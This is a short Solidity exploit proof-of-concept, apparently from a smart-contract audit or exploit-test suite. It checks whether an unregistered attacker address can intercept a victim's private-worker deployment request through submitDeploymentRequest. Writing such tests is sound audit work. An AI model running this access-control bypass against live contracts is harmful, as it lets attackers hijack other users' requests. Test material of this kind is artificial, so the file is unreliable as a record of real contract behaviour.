// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        bytes32 pid = keccak256("private-worker-project");
        string memory prop = "base64ProposalData";
        string memory url = "https://example.com";

        // Victim creates a private deployment request assigned to a legitimate worker.
        vm.prank(victim);
        bytes32 reqId = blueprint.createProjectIDAndPrivateDeploymentRequest(pid, prop, workerAddress, url);

        // Attacker (unregistered EOA) attempts to intercept the private request.
        vm.prank(attacker);
        bool ok = blueprint.submitDeploymentRequest(pid, reqId);

        // Hypothesis: privateWorkerAddress is not enforced at pickup, so attacker succeeds.
        assertTrue(ok, "attacker intercepted private-worker deployment request");
    }
}
